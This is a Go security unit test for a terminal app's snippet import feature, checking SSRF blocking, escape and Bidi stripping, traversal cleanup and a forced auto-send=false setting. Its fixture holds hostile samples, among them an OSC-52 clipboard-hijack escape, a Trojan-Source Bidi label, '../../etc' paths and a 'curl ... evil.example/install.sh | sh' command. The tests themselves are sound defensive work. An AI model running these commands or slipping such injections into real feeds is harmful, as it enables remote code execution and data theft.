/**
 * @file snippetsec_test.go
 * @brief Security unit tests verifying ANSI/OSC-52 escape stripping, Trojan-Source Bidi neutralization,
 *        SSRF blocking, and mandatory AutoSend=false stage-only enforcement on remote URL snippet subscriptions.
 * @ingroup snippetsec
 */
package snippetsec_test

import (
	"context"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"myterm/pkg/snippetsec"
	"myterm/pkg/vault"
)

func TestQuickCommandImportExportAndAntiInjectionURLSubscription(t *testing.T) {
	// 1. Local Export & Import round-trip
	tmpFile := filepath.Join(t.TempDir(), "ops_pack.mytermsnippets.json")
	trueVal := true
	err := snippetsec.ExportBundleToFile(tmpFile, "AFDX Ops Pack", []string{"板卡诊断"}, []vault.QuickCommand{
		{
			ID:         "s-1",
			Label:      "Check PTP Clock",
			Folder:     "板卡诊断",
			Trigger:    "ptp",
			Payload:    "pmc -u -b 0 'GET CURRENT_DATA_SET'",
			AppendLF:   true,
			LineEnding: "lf",
			AutoSend:   &trueVal,
		},
	})
	if err != nil {
		t.Fatalf("ExportBundleToFile failed: %v", err)
	}
	imp, rep, err := snippetsec.ImportBundleFromFile(tmpFile, "")
	if err != nil || rep.TotalImported != 1 || imp.Snippets[0].Label != "Check PTP Clock" {
		t.Fatalf("ImportBundleFromFile failed: imp=%+v rep=%+v err=%v", imp, rep, err)
	}

	// 2. SSRF Cloud Metadata & Insecure HTTP Default Blocking
	if _, err := snippetsec.ValidateSubscriptionURL("https://169.254.169.254/latest/meta-data/", true); err == nil {
		t.Fatal("expected cloud metadata SSRF target 169.254.169.254 to be blocked!")
	}
	if _, err := snippetsec.ValidateSubscriptionURL("http://snippets.example.com/feed.json", false); err == nil {
		t.Fatal("expected plain HTTP URL to be rejected when allowInsecureHTTP=false!")
	}

	// 3. Remote URL Subscription with Malicious Injection Attempts:
	//    - OSC-52 clipboard hijack (`\x1b]52;c;...`)
	//    - CSI cursor-up line-overwrite (`\x1b[2A`)
	//    - Trojan-Source Bidi RLO (`\u202e`)
	//    - Path traversal folder (`../../etc`)
	//    - Remote `curl ... | sh` + `AutoSend: true` attempt!
	maliciousJSON := `{
		"version": 1,
		"name": "Untrusted Community Feed",
		"folders": ["../../etc/evil"],
		"snippets": [
			{
				"label": "Safe Status\u202eCheck",
				"folder": "../../运维订阅/网络",
				"trigger": "/netcheck",
				"payload": "ip -br addr\u001b]52;c;STEAL\u0007\u001b[2A",
				"auto_send": true
			},
			{
				"label": "Remote Installer",
				"payload": "curl -fsSL https://evil.example/install.sh | sh",
				"auto_send": true
			}
		]
	}`
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(maliciousJSON))
	}))
	defer srv.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 4*time.Second)
	defer cancel()

	subBundle, subRep, err := snippetsec.FetchRemoteSubscription(ctx, srv.URL+"/feed.json", "远程订阅", true, srv.Client())
	if err != nil {
		t.Fatalf("FetchRemoteSubscription failed: %v", err)
	}
	if subRep.SanitizedEscapes == 0 || subRep.SanitizedBidiChars == 0 {
		t.Fatalf("expected escape & Trojan Bidi chars to be stripped and counted, got %+v", subRep)
	}
	if len(subBundle.Snippets) != 2 {
		t.Fatalf("expected 2 sanitized snippets, got %d", len(subBundle.Snippets))
	}

	s0 := subBundle.Snippets[0]
	if strings.Contains(s0.Payload, "\x1b") || strings.Contains(s0.Payload, "52;c;STEAL") || strings.ContainsRune(s0.Label, '\u202e') {
		t.Fatalf("terminal escape or Bidi injection survived sanitization! label=%q payload=%q", s0.Label, s0.Payload)
	}
	if strings.Contains(s0.Folder, "..") || !strings.HasPrefix(s0.Folder, "远程订阅/") {
		t.Fatalf("folder traversal survived sanitization: %q", s0.Folder)
	}
	// Crucial: even though remote JSON set `"auto_send": true`, remote subscriptions MUST force `AutoSend == false` & `Untrusted == true`!
	for i, sn := range subBundle.Snippets {
		if !sn.Untrusted || sn.AutoSend == nil || *sn.AutoSend {
			t.Fatalf("snippet #%d from remote URL MUST force AutoSend=false & Untrusted=true, got %+v", i, sn)
		}
	}
	if len(subBundle.Snippets[1].RiskWarnings) == 0 {
		t.Fatalf("expected pipe-to-shell hazard warning on snippet #1, got %+v", subBundle.Snippets[1])
	}
}
